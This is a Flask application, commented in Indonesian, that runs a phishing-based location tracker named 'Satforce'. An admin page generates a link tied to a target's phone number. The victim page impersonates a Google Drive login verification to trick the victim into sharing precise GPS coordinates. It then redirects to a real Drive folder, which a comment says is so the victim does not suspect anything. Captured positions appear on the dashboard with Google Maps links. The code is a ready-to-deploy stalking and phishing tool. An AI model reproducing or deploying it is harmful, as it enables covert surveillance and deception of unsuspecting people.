from flask import Flask, render_template_string, request, jsonify
import json
import os
from datetime import datetime
import base64

app = Flask(__name__)

# Folder untuk menyimpan data koordinat
DATA_FOLDER = "data"
DB_FILE = os.path.join(DATA_FOLDER, "database.json")

if not os.path.exists(DATA_FOLDER):
    os.makedirs(DATA_FOLDER)

if not os.path.exists(DB_FILE):
    with open(DB_FILE, "w") as f:
        json.dump([], f)

# --- HALAMAN DASHBOARD ADMIN ---
ADMIN_HTML = """
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Satforce Admin Dashboard</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <style>
        body { background-color: #020617; font-family: monospace; }
        .card { background: rgba(15, 23, 42, 0.8); border: 1px solid #1e293b; }
    </style>
</head>
<body class="text-slate-300 p-4 md:p-10">
    <div class="max-w-2xl mx-auto">
        <div class="card p-8 rounded-[2.5rem] shadow-2xl mb-8">
            <h1 class="text-blue-500 font-black text-2xl tracking-tighter">SATFORCE CLOUD v55</h1>
            <p class="text-[10px] text-slate-500 uppercase tracking-widest mb-8 italic">Sistem Pelacakan Global Berbasis Web</p>
            
            <div class="space-y-4">
                <input type="number" id="phone" placeholder="Masukkan Nomor HP Target (08...)" 
                       class="w-full bg-black border border-slate-800 p-4 rounded-2xl text-blue-400 focus:outline-none focus:border-blue-600 transition-all">
                <button onclick="generate()" class="w-full bg-blue-600 hover:bg-blue-700 text-white font-bold py-4 rounded-2xl shadow-lg transition-all">
                    BUAT LINK PELACAK
                </button>
            </div>

            <div id="result" class="hidden mt-6 p-4 bg-black/50 border border-dashed border-slate-700 rounded-2xl">
                <p class="text-[10px] text-slate-500 mb-2 uppercase">Kirim link ini ke target:</p>
                <p id="urlDisplay" class="text-xs text-blue-400 break-all mb-4"></p>
                <button onclick="copyLink()" class="w-full bg-slate-800 text-[10px] py-2 rounded-xl hover:bg-slate-700 transition">SALIN LINK</button>
            </div>
        </div>

        <div id="logs" class="space-y-4">
            <!-- Data akan masuk ke sini secara otomatis -->
            <p class="text-center text-slate-600 text-xs py-10">Menunggu data masuk...</p>
        </div>
    </div>

    <script>
        function generate() {
            const num = document.getElementById('phone').value;
            if(!num) return alert("Masukkan nomor target!");
            const link = window.location.origin + "/v/" + btoa(num);
            document.getElementById('urlDisplay').innerText = link;
            document.getElementById('result').classList.remove('hidden');
        }

        function copyLink() {
            const text = document.getElementById('urlDisplay').innerText;
            navigator.clipboard.writeText(text).then(() => alert("Link disalin!"));
        }

        async function fetchLogs() {
            const res = await fetch('/api/get_data');
            const data = await res.json();
            const container = document.getElementById('logs');
            
            if(data.length > 0) {
                container.innerHTML = data.reverse().map(log => `
                    <div class="card p-6 rounded-[2rem] shadow-xl">
                        <div class="flex justify-between items-center mb-4">
                            <span class="text-blue-400 text-xs font-bold uppercase tracking-widest">${log.phone}</span>
                            <span class="text-[10px] text-slate-600">${log.time}</span>
                        </div>
                        <div class="bg-black/30 p-4 rounded-2xl border border-slate-800/50 mb-4">
                            <p class="text-emerald-400 text-sm font-bold">📍 ${log.lat}, ${log.lon}</p>
                        </div>
                        <a href="https://www.google.com/maps?q=${log.lat},${log.lon}" target="_blank" 
                           class="block text-center bg-blue-600/10 border border-blue-500/20 text-blue-400 text-[10px] font-bold py-3 rounded-xl hover:bg-blue-500/20 transition">
                           BUKA DI GOOGLE MAPS
                        </a>
                    </div>
                `).join('');
            }
        }
        setInterval(fetchLogs, 5000);
        fetchLogs();
    </script>
</body>
</html>
"""

# --- HALAMAN TARGET (LINK VERIFIKASI) ---
TARGET_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google Drive - Konfirmasi Keamanan</title>
    <script src="https://cdn.tailwindcss.com"></script>
</head>
<body class="bg-white flex items-center justify-center min-h-screen p-6 font-sans">
    <div class="w-full max-w-sm text-center">
        <img src="https://upload.wikimedia.org/wikipedia/commons/1/12/Google_Drive_icon_%282020%29.svg" class="w-14 mx-auto mb-6">
        <h1 class="text-xl font-bold text-gray-800 mb-2">Verifikasi Login</h1>
        <p class="text-sm text-gray-500 mb-10 leading-relaxed">Sistem mendeteksi upaya login baru untuk nomor <span id="targetNum" class="font-bold text-blue-600"></span>. Sinkronisasi lokasi diperlukan untuk memverifikasi perangkat Anda.</p>
        
        <div id="loading" class="hidden flex flex-col items-center py-6">
            <div class="w-8 h-8 border-4 border-blue-600 border-t-transparent rounded-full animate-spin mb-4"></div>
            <p class="text-blue-600 text-[10px] font-bold uppercase tracking-widest">Menghubungkan ke satelit...</p>
        </div>

        <button id="btn" onclick="capture()" class="w-full bg-blue-600 hover:bg-blue-700 text-white font-bold py-4 rounded-xl shadow-lg active:scale-95 transition-all">SINKRONKAN LOKASI</button>
    </div>
    <script>
        const id = window.location.pathname.split('/').pop();
        let phone = "User";
        try { phone = atob(id); } catch(e) {}
        document.getElementById('targetNum').innerText = phone;

        function capture() {
            document.getElementById('btn').style.display = 'none';
            document.getElementById('loading').classList.remove('hidden');
            
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(async (pos) => {
                    const data = {
                        phone: phone,
                        lat: pos.coords.latitude,
                        lon: pos.coords.longitude
                    };

                    await fetch('/api/submit', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify(data)
                    });
                    
                    // Alihkan ke drive asli agar tidak curiga
                    window.location.href = "https://drive.google.com/drive/folders/10iaw1yTF2uQhaMJgOmt3mnM7rVeV6btD";
                }, () => {
                    alert("Akses lokasi ditolak! Verifikasi gagal.");
                    location.reload();
                }, { enableHighAccuracy: true });
            }
        }
    </script>
</body>
</html>
"""

# --- ROUTING FLASK ---
@app.route('/admin-satforce')
def admin():
    return render_template_string(ADMIN_HTML)

@app.route('/v/<id>')
def target(id):
    return render_template_string(TARGET_HTML)

@app.route('/api/get_data')
def get_data():
    with open(DB_FILE, "r") as f:
        return jsonify(json.load(f))

@app.route('/api/submit', methods=['POST'])
def submit():
    data = request.json
    data['time'] = datetime.now().strftime("%d-%m-%Y %H:%M:%S")

    with open(DB_FILE, "r+") as f:
        logs = json.load(f)
        logs.append(data)
        if len(logs) > 50: logs.pop(0)
        f.seek(0)
        f.truncate()
        json.dump(logs, f)
    
    return "OK"

if __name__ == "__main__":
    # Gunakan port dari environment (Render/Koyeb)
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
